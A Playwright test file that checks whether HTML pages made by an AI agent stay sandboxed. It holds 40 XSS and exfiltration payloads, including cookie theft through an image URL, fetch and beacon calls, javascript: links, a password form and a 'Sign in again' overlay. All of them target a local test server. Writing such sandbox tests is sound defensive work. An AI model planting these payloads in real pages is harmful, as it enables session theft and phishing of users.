/**
 * A page that an agent has made (TLK-1, docs/agents/sheets.md#pages) stands closed beside the conversation. Here are 40 ways in which such a page could reach the
 * network, read the session, open a window or leave its frame. Each one is tried three times: in an open page, where it has to work, or the test would show
 * nothing; through the agent, which hears what was taken out; and past the program that cleans pages, so that only the frame and its policy hold it.
 */
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import type { Page, Route } from '@playwright/test'
import { expectAccessible } from './support/axe.ts'
import { expect, test } from './support/bench.ts'
import { talking } from './support/talk.ts'

interface Way { name: string; html(out: string): string; /** What somebody presses in it. */ press?: string }
const script = (code: string): string => `<script>${code}</script>`
const way = (name: string, html: Way['html'], press?: string): Way => ({ name, html, ...(press && { press }) })
const WAYS: readonly Way[] = [
  way('a script that asks an address', (out) => script(`fetch('${out}', { mode: 'no-cors' })`)),
  way('a script that sends the session along', (out) => script(`new Image().src = '${out}?' + document.cookie`)),
  way('a script from outside', (out) => `<script src="${out}"></script>`),
  way('a module from outside', (out) => script(`import('${out}')`)),
  way('a script that sends when the page goes', (out) => script(`navigator.sendBeacon('${out}', 'x')`)),
  way('a line that stays open', (out) => script(`new EventSource('${out}')`)),
  way('a socket', (out) => script(`new WebSocket('${out.replace('http', 'ws')}')`)),
  way('a request of the old kind', (out) => script(`const r = new XMLHttpRequest(); r.open('GET', '${out}'); r.send()`)),
  way('a script that puts the whole window elsewhere', (out) => script(`top.location.href = '${out}'`)),
  way('a script that reads the page around it', (out) => script(`fetch('${out}?' + parent.document.title, { mode: 'no-cors' })`)),
  way('a script that writes to the page around it', (out) => script(`parent.document.title = 'changed'; parent.postMessage('changed', '*'); fetch('${out}', { mode: 'no-cors' })`)),
  way('a script that keeps something in the browser', (out) => script(`localStorage.setItem('from the page', 'x'); fetch('${out}?' + localStorage.length, { mode: 'no-cors' })`)),
  way('a script that opens a window', (out) => script(`window.open('${out}')`)),
  way('a picture that is not there, with a program', (out) => `<img src="data:image/png;base64,x" onerror="fetch('${out}', { mode: 'no-cors' })">`),
  way('a drawing with a program', (out) => `<svg onload="fetch('${out}', { mode: 'no-cors' })"><rect width="9" height="9"/></svg>`),
  way('a page that begins with a program', (out) => `</p><body onload="fetch('${out}', { mode: 'no-cors' })">`),
  way('something that opens by itself', (out) => `<details open ontoggle="fetch('${out}', { mode: 'no-cors' })"><summary>More</summary>x</details>`),
  way('something that moves', (out) => `<style>@keyframes go { to { opacity: 1 } }</style><i style="animation: go 1ms" onanimationstart="fetch('${out}', { mode: 'no-cors' })">x</i>`),
  way('a link that is a program', (out) => `<a href="javascript:void fetch('${out}', { mode: 'no-cors' })" id="press">Go on</a>`, '#press'),
  way('a program hidden in a drawing', (out) => `<svg><style><img src=x onerror="fetch('${out}', { mode: 'no-cors' })"></style></svg>`),
  way('a page inside it', (out) => `<iframe src="${out}"></iframe>`),
  way('a page inside it that is written there', (out) => `<iframe srcdoc="<script>fetch('${out}', { mode: 'no-cors' })</script>"></iframe>`),
  way('an object', (out) => `<object data="${out}" type="text/html"></object>`),
  way('an embedded thing', (out) => `<embed src="${out}" type="text/html">`),
  way('a picture', (out) => `<img src="${out}" alt="x">`),
  way('a picture in several sizes', (out) => `<img srcset="${out} 1x, ${out} 2x" alt="x">`),
  way('a picture for wide windows', (out) => `<picture><source srcset="${out}"><img alt="x"></picture>`),
  way('a picture where no program runs', (out) => `<noscript><img src="${out}" alt="x"></noscript>${script(`new Image().src = '${out}'`)}`),
  way('the cover of a film', (out) => `<video poster="${out}" controls></video>`),
  way('a sound', (out) => `<audio src="${out}" preload="auto" controls></audio>`),
  way('a picture in a drawing', (out) => `<svg width="20" height="20"><image href="${out}" width="20" height="20"/></svg>`),
  way('a background', (out) => `<p style="background: url('${out}')">x</p>`),
  way('a background in a style', (out) => `<style>body { background-image: url(${out}) }</style>`),
  way('a style from outside', (out) => `<link rel="stylesheet" href="${out}">`),
  way('a style that brings another one', (out) => `<style>@import "${out}";</style>`),
  way('a letter from outside', (out) => `<style>@font-face { font-family: far; src: url(${out}) } p { font-family: far }</style><p>x</p>`),
  way('a page that goes on by itself', (out) => `<meta http-equiv="refresh" content="0;url=${out}">`),
  way('a form', (out) => `<form action="${out}" method="post"><input name="password" type="password" value="x"><button id="press">Sign in</button></form>`, '#press'),
  way('a link in a new window', (out) => `<a href="${out}" target="_blank" id="press">More</a>`, '#press'),
  way('a link for the whole window', (out) => `<a href="${out}" target="_top" id="press">More</a>`, '#press'),
]

/** A place outside. It writes down who comes, and shows each way in an open page. */
class Outside {
  readonly came = new Set<string>()
  private constructor(private readonly server: Server, readonly origin: string) {}

  static async open(): Promise<Outside> {
    const server = createServer((request, response) => {
      const [, kind, number] = new URL(request.url!, 'http://out.test').pathname.split('/')
      const html = (text: string): void => void response.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(text)
      if (kind === 'open') return html(`<title>open</title><iframe src="/raw/${number}"></iframe>`)
      // a picture that is not there
      if (kind === 'raw' && !WAYS[Number(number)]) return void response.writeHead(404).end()
      if (kind === 'raw') return html(`<p>x</p>${WAYS[Number(number)]!.html(outside.address(Number(number)))}`)
      if (kind === 'came') outside.came.add(number!)
      return html('<p>outside</p>')
    })
    server.on('upgrade', (request, socket) => { outside.came.add(request.url!.split('/')[2]!); socket.destroy() })
    await new Promise<void>((done) => server.listen(0, '127.0.0.1', done))
    const outside = new Outside(server, `http://127.0.0.1:${(server.address() as AddressInfo).port}`)
    return outside
  }

  address(number: number): string {
    return `${this.origin}/came/${number}/x`
  }

  close(): void {
    this.server.closeAllConnections()
    this.server.close()
  }
}
const frame = (page: Page) => page.locator('iframe').first().contentFrame()

test('40 ways out of a page: each works in an open page, and none beside a conversation', async ({ bench, browser }) => {
  test.setTimeout(120_000)
  expect(new Set(WAYS.map(({ name }) => name)).size).toBe(40)
  const outside = await Outside.open()
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 }, locale: 'en-GB' })
  context.setDefaultTimeout(10_000)
  try {
    // where nothing holds it, each of them comes through
    const free = await browser.newContext()
    await Promise.all(Array.from({ length: 5 }, async (_, lane) => {
      for (let at = lane; at < WAYS.length; at += 5) {
        const page = await free.newPage()
        await page.goto(`${outside.origin}/open/${at}`, { waitUntil: 'commit' })
        const { press, name } = WAYS[at]!
        if (press) await frame(page).locator(press).click()
        await expect.poll(() => outside.came.has(String(at)), { message: `in an open page, ${name}` }).toBe(true)
        await page.close({ runBeforeUnload: false })
      }
    }))
    await free.close()
    outside.came.clear()

    // through the agent: what is taken out is named, and the rest of the page stands there
    await bench.tell('sheets', {
      area: 'sheet-two',
      says: { 'Make a page with everything.': [{ tool: 'show-sheet', input: { kind: 'page', title: 'Everything at once', text: `<h1>Our lamps</h1><p>They shine.</p>${WAYS.map(({ html }, at) => html(outside.address(at))).join('\n')}<p>To the end.</p>` } }, 'It is there.'] },
    })
    const { page, write } = await talking(bench, context, 'Good morning.', { area: 'sheet-two' })
    await write('Make a page with everything.')
    const sheet = page.getByRole('complementary').filter({ has: page.locator('[data-sheet-pane=page]') })
    await expect(frame(page).getByText('To the end.')).toBeVisible()
    await expect(sheet).toContainText('Pages run closed: no network, no cookies, no programs.')
    const refused = sheet.locator('[data-sheet-refused]')
    // they are many, so the list is closed, and the page has its room
    await expect(refused.getByRole('listitem').first()).toBeHidden()
    expect((await page.locator('iframe').boundingBox())!.height).toBeGreaterThan(400)
    await refused.locator('summary').click()
    await expect(refused).toContainText('A program:')
    await expect(refused).toContainText(`Something from another address: ${outside.address(24)}`)
    await expect(refused).toContainText('A form that sends something:')
    await expect(refused).toContainText('A link that leads away:')
    await expect(refused).toContainText('Another page inside it:')
    // nothing is left that somebody could press
    await expect(frame(page).locator('form, button, input, script, iframe, a[href^="http"], a[href^="javascript"]')).toHaveCount(0)
    expect((await bench.tell('sheets', { area: 'sheet-two' })).answers.at(-1)).toContain('taken out')
    await expectAccessible(page)
    await page.waitForTimeout(500)
    expect([...outside.came]).toEqual([])

    // past that program: the page comes as somebody has written it, with the real headers of the Runtime, into the real frame
    const heard: string[] = []
    context.on('page', () => heard.push('a window has opened'))
    page.on('dialog', (dialog) => { heard.push(`a dialog: ${dialog.message()}`); void dialog.dismiss() })
    page.on('download', () => heard.push('a file was saved'))
    await page.evaluate(() => window.addEventListener('message', ({ data }) => Object.assign(window, { message: data })))
    const [address, title] = [page.url(), await page.title()]
    let at = 0
    const shown = /\/sheets\/1\/versions\/1\/shown$/
    await page.route(shown, async (route: Route) => {
      const answer = await route.fetch()
      await route.fulfill({ response: answer, body: `<!doctype html><p id="there" data-at="${at}">Way ${at}</p>${WAYS[at]!.html(outside.address(at))}` })
    })
    const place = page.locator('iframe')
    await expect(place).toHaveAttribute('sandbox', '')
    for (at = 0; at < WAYS.length; at++) {
      const { name, press } = WAYS[at]!
      // Firefox shows the page each time, but now and then the tests lose hold of a frame that loads its address again: then once more
      await expect(async () => {
        await place.evaluate((one: HTMLIFrameElement) => { one.src = one.src.replace(/(\?.*)?$/, '') })
        await expect(frame(page).locator(`#there[data-at="${at}"]`), name).toBeVisible({ timeout: 3000 })
      }).toPass({ timeout: 20_000 })
      if (press) await frame(page).locator(press).click()
      await page.waitForTimeout(150)
      expect([page.url(), await page.title(), heard, [...outside.came]], name).toEqual([address, title, [], []])
    }
    await page.waitForTimeout(700)
    expect([[...outside.came], heard, await page.evaluate(() => [(window as { message?: unknown }).message ?? null, Object.keys(localStorage).filter((key) => key.startsWith('from'))])]).toEqual([[], [], [null, []]])
  } finally {
    outside.close()
    await context.close()
  }
})

test('a page cannot look like a part of the Console, and its address alone gives a file', async ({ bench, browser }) => {
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 }, locale: 'en-GB', acceptDownloads: true })
  context.setDefaultTimeout(10_000)
  const cover = '<style>html, body { margin: 0; background: #fff } .over { position: fixed; inset: -2000px; width: 9999px; height: 9999px; z-index: 2147483647; background: #fff }</style><div class="over"><h1>Sign in again</h1></div><p style="position:absolute;left:-900px">left</p>'
  await bench.tell('sheets', { area: 'sheet-three', says: { 'A page over everything': [{ tool: 'show-sheet', input: { kind: 'page', title: 'Over everything', text: cover } }, 'It is there.'] } })
  const { page, write, get, conversation } = await talking(bench, context, 'Good morning.', { area: 'sheet-three' })
  await write('A page over everything')
  const sheet = page.getByRole('complementary').filter({ has: page.locator('[data-sheet-pane=page]') })
  const place = page.locator('iframe')
  await expect(place).toBeVisible()
  // what the Console says about it stands around it, and is what somebody meets there
  const around = () =>
    place.evaluate((frame) => {
      const { left, right, top, bottom } = frame.getBoundingClientRect()
      return [[left - 6, top + 20], [right + 6, top + 20], [left + 20, top - 6], [left + 20, bottom + 6]].map(([x, y]) => document.elementFromPoint(x!, y!)?.tagName).includes('IFRAME')
    })
  await expect.poll(around).toBe(false)
  await expect(sheet.getByRole('heading', { name: 'Over everything' })).toBeInViewport()
  await expect(place).toHaveAccessibleName('Over everything')
  // whoever types the address has the words of a model under the name of the Console. It comes as a file instead
  const { version } = (await get(`conversations/${conversation}/sheets`)).sheets[0]
  const address = `${bench.address}/api/v1/areas/sheet-three/conversations/${conversation}/sheets/1/versions/${version}/shown`
  const other = await context.newPage()
  const [download] = await Promise.all([other.waitForEvent('download'), other.goto(address).catch(() => null)])
  expect(download.suggestedFilename()).toBe('Over everything.html')
  await context.close()
})
